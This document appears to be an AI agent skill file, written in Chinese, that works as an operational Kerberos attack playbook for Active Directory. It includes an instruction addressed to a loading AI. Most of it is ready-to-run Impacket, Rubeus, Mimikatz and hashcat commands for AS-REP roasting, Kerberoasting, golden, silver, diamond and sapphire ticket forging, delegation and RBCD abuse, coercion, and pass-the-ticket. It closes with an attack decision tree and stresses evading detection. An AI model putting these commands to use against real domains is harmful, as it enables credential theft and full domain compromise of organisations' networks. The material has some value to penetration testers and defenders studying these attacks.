---
name: active-directory-kerberos-attacks
description: >-
  Active Directory 的 Kerberos 攻击手册。在通过 AS-REP roasting、Kerberoasting、golden/silver/diamond 票据、委派滥用或 pass-the-ticket 攻击针对 AD 认证时使用。
---

# SKILL：Kerberos 攻击手册 — 专家 AD 攻击指南

> **AI 加载指令**：针对 AD 环境的专家级 Kerberos 攻击技术。涵盖 AS-REP roasting、Kerberoasting、golden/silver/diamond/sapphire 票据、委派攻击、pass-the-ticket 以及 overpass-the-hash。基础模型会遗漏票据类型区别、委派链的细微差别以及检测规避的权衡。

## 0. 相关路由

深入之前，考虑加载：

- [active-directory-acl-abuse](../active-directory-acl-abuse/SKILL.md) 用于通常与 Kerberos 串联的基于 ACL 的 AD 攻击
- [active-directory-certificate-services](../active-directory-certificate-services/SKILL.md) 用于基于 ADCS 的持久化（黄金证书）
- [ntlm-relay-coercion](../ntlm-relay-coercion/SKILL.md) 用于补充 Kerberos 滥用的 NTLM 中继攻击
- [windows-lateral-movement](../windows-lateral-movement/SKILL.md) 在获得票据后用于横向移动

### 高级参考

当你需要以下内容时，也请加载 [KERBEROS_ATTACK_CHAINS.md](./KERBEROS_ATTACK_CHAINS.md)：
- 结合 Kerberos 与 ACL 滥用、ADCS 和中继的多步攻击链
- 从立足点到域管理员的端到端场景
- 链式委派攻击流程

---

## 1. KERBEROS 认证入门

```
Client              KDC (DC)              Service
  │                   │                     │
  │── AS-REQ ────────→│                     │  (1) Request TGT with user creds
  │←─ AS-REP ─────────│                     │  (2) Receive TGT (encrypted with krbtgt hash)
  │                   │                     │
  │── TGS-REQ ───────→│                     │  (3) Present TGT, request service ticket
  │←─ TGS-REP ────────│                     │  (4) Receive TGS (encrypted with service hash)
  │                   │                     │
  │── AP-REQ ─────────────────────────────→│  (5) Present TGS to service
  │←─ AP-REP ──────────────────────────────│  (6) Mutual auth (optional)
```

---

## 2. AS-REP ROASTING

拥有“不需要 Kerberos 预认证”设置的账户可以在不知道其密码的情况下被查询 AS-REP。

### 枚举易受攻击的用户

```bash
# Impacket — from Linux
GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip DC_IP -format hashcat -outputfile asrep.txt

# Impacket — with domain creds (enumerate automatically)
GetNPUsers.py DOMAIN/user:password -dc-ip DC_IP -request

# Rubeus — from Windows (domain-joined)
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# PowerView — enumerate users
Get-DomainUser -PreauthNotRequired | Select-Object samaccountname
```

### 破解 AS-REP 哈希

```bash
# Hashcat mode 18200
hashcat -m 18200 asrep.txt rockyou.txt --rules-file best64.rule

# John
john asrep.txt --wordlist=rockyou.txt
```

---

## 3. KERBEROASTING

任何域用户都可以为拥有 SPN 的账户请求 TGS。TGS 使用服务账户的 NTLM 哈希加密。

### 请求服务票据

```bash
# Impacket
GetUserSPNs.py DOMAIN/user:password -dc-ip DC_IP -request -outputfile tgs.txt

# Rubeus (from Windows)
Rubeus.exe kerberoast /outfile:tgs.txt

# Rubeus — target specific SPN / high-value accounts
Rubeus.exe kerberoast /user:svc_sql /outfile:tgs_sql.txt

# PowerView + manual request
Get-DomainUser -SPN | Select-Object samaccountname,serviceprincipalname
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/db.domain.com"
```

### 破解 TGS 哈希

```bash
# Hashcat mode 13100 (RC4) or 19700 (AES)
hashcat -m 13100 tgs.txt rockyou.txt --rules-file best64.rule

# RC4 tickets crack much faster than AES256 — target RC4 if possible
# Rubeus: /tgtdeleg forces RC4 on some configs
Rubeus.exe kerberoast /tgtdeleg
```

---

## 4. 票据伪造 — GOLDEN、SILVER、DIAMOND、SAPPHIRE

### 黄金票据

使用 `krbtgt` 哈希伪造 TGT → 冒充任意用户，包括不存在的用户。

```bash
# Impacket — forge golden ticket
ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain DOMAIN.COM administrator

# Mimikatz
kerberos::golden /user:administrator /domain:DOMAIN.COM /sid:S-1-5-21-... /krbtgt:KRBTGT_HASH /ptt

# Rubeus
Rubeus.exe golden /rc4:KRBTGT_HASH /user:administrator /domain:DOMAIN.COM /sid:S-1-5-21-... /ptt
```

**前提条件**：krbtgt NTLM 哈希（来自 DCSync 或 NTDS.dit）
**持久化**：直到 krbtgt 密码被更改**两次**之前一直有效

### 白银票据

使用服务账户的哈希伪造 TGS → 仅能访问特定服务，不与 KDC 交互。

```bash
# Impacket — forge silver ticket for CIFS (file share)
ticketer.py -nthash SERVICE_HASH -domain-sid S-1-5-21-... -domain DOMAIN.COM -spn cifs/target.domain.com administrator

# Mimikatz
kerberos::golden /user:administrator /domain:DOMAIN.COM /sid:S-1-5-21-... /target:target.domain.com /service:cifs /rc4:SERVICE_HASH /ptt
```

| 目标服务 | SPN 格式 | 用途 |
|---|---|---|
| 文件共享 | `cifs/host` | 访问 SMB 共享 |
| WinRM | `http/host` | 远程 PowerShell |
| LDAP | `ldap/dc` | 类 DCSync 查询 |
| MSSQL | `MSSQLSvc/host:1433` | 数据库访问 |
| Exchange | `http/mail.domain.com` | 邮箱访问 |

### 钻石票据

修改合法签发的 TGT → 比黄金票据更难检测。

```bash
# Rubeus — request real TGT then modify PAC
Rubeus.exe diamond /krbkey:KRBTGT_AES256 /user:administrator /domain:DOMAIN.COM /dc:DC01.DOMAIN.COM /ticketuser:targetadmin /ticketuserid:500 /groups:512 /ptt
```

**优势**：票据的元数据（时间戳、加密类型）与真实 TGT 的签发一致。

### 蓝宝石票据

使用 S4U2Self 为目标用户获取真实 PAC，然后将其嵌入伪造的票据中。

```bash
# Rubeus
Rubeus.exe diamond /krbkey:KRBTGT_AES256 /ticketuser:administrator /ticketuserid:500 /groups:512 /tgtdeleg /ptt
```

**优势**：PAC 是来自 KDC 的真实副本，使检测极其困难。

---

## 5. 委派攻击

### 无约束委派

具有无约束委派的主机会在内存中存储用户的 TGT。

```bash
# Enumerate (PowerView)
Get-DomainComputer -Unconstrained | Select-Object dnshostname

# Coerce admin authentication → capture TGT (Rubeus monitor mode)
Rubeus.exe monitor /interval:5 /nowrap

# Trigger via PrinterBug / PetitPotam → DC authenticates → TGT captured
SpoolSample.exe DC01.domain.com COMPROMISED_HOST.domain.com
```

### 约束委派（S4U2Proxy）

```bash
# Enumerate
Get-DomainComputer -TrustedToAuth | Select-Object dnshostname,msds-allowedtodelegateto

# S4U2Self + S4U2Proxy → get TGS for allowed service as any user
getST.py -spn cifs/target.domain.com -impersonate administrator DOMAIN/svc_account:password -dc-ip DC_IP

# Rubeus
Rubeus.exe s4u /user:svc_account /rc4:HASH /impersonateuser:administrator /msdsspn:cifs/target.domain.com /ptt
```

### 基于资源的约束委派（RBCD）

需要对目标的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 拥有写权限。

```bash
# 1. Create or control a computer account (MAQ > 0)
addcomputer.py -computer-name 'FAKE$' -computer-pass 'P@ss123' -dc-ip DC_IP DOMAIN/user:password

# 2. Set RBCD on target
rbcd.py -delegate-from 'FAKE$' -delegate-to 'TARGET$' -dc-ip DC_IP -action write DOMAIN/user:password

# 3. S4U2Self + S4U2Proxy from controlled account
getST.py -spn cifs/TARGET.DOMAIN.COM -impersonate administrator DOMAIN/'FAKE$':'P@ss123' -dc-ip DC_IP

# 4. Use the ticket
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass DOMAIN/administrator@TARGET.DOMAIN.COM
```

---

## 6. PASS-THE-TICKET 与 OVERPASS-THE-HASH

### Pass-the-Ticket

```bash
# Impacket — use .ccache ticket
export KRB5CCNAME=/path/to/ticket.ccache
psexec.py -k -no-pass DOMAIN/administrator@target.domain.com

# Mimikatz — inject .kirbi ticket into session
kerberos::ptt ticket.kirbi

# Rubeus
Rubeus.exe ptt /ticket:base64_ticket_blob
```

### Overpass-the-Hash（Pass-the-Key）

使用 NTLM 哈希请求 Kerberos TGT → 纯 Kerberos 认证（避免产生 NTLM 日志）。

```bash
# Impacket
getTGT.py DOMAIN/user -hashes :NTLM_HASH -dc-ip DC_IP
export KRB5CCNAME=user.ccache

# Rubeus (from Windows)
Rubeus.exe asktgt /user:administrator /rc4:NTLM_HASH /ptt

# Mimikatz
sekurlsa::pth /user:administrator /domain:DOMAIN.COM /ntlm:NTLM_HASH /run:cmd.exe
```

---

## 7. KERBEROS 双跳问题

当通过 Kerberos 跨两跳认证（A → B → C）时，默认情况下 B 无法将 A 的凭据转发给 C。

### 解决方案

| 方法 | 方式 | 风险 |
|---|---|---|
| CredSSP | 将真实凭据发送给 B | 凭据暴露 |
| B 上的无约束委派 | B 存储 A 的 TGT | 权限过宽 |
| 约束委派 | 允许 B 委派给 C | 首选 — 范围受限 |
| RBCD | C 信任 B 进行委派 | 现代且灵活 |
| Invoke-Command 嵌套 | 嵌套会话中的 `-Credential` 参数 | 在脚本中暴露密码 |

---

## 8. KERBEROS 攻击决策树

```
AD environment — targeting Kerberos
│
├── Have domain user creds?
│   ├── Kerberoast → crack service account hashes (§3)
│   ├── Enumerate users without preauth → AS-REP roast (§2)
│   ├── Enumerate delegation → unconstrained/constrained/RBCD (§5)
│   └── Enumerate SPNs for high-value accounts
│
├── Have service account hash?
│   ├── Silver ticket for that service (§4)
│   └── If constrained delegation → S4U2Proxy chain (§5)
│
├── Have krbtgt hash?
│   ├── Golden ticket → any user, any service (§4)
│   ├── Diamond ticket → stealthier forging (§4)
│   └── Sapphire ticket → hardest to detect (§4)
│
├── Compromised host with unconstrained delegation?
│   ├── Monitor for incoming TGTs (Rubeus monitor)
│   ├── Coerce DC authentication (PrinterBug/PetitPotam)
│   └── Capture DC TGT → DCSync
│
├── Can write to target's msDS-AllowedToActOnBehalfOfOtherIdentity?
│   └── RBCD attack (§5) → create machine account + delegate
│
├── Have NTLM hash but need Kerberos auth?
│   └── Overpass-the-Hash → request TGT (§6)
│
└── Have .kirbi / .ccache ticket?
    └── Pass-the-Ticket → use directly (§6)
```
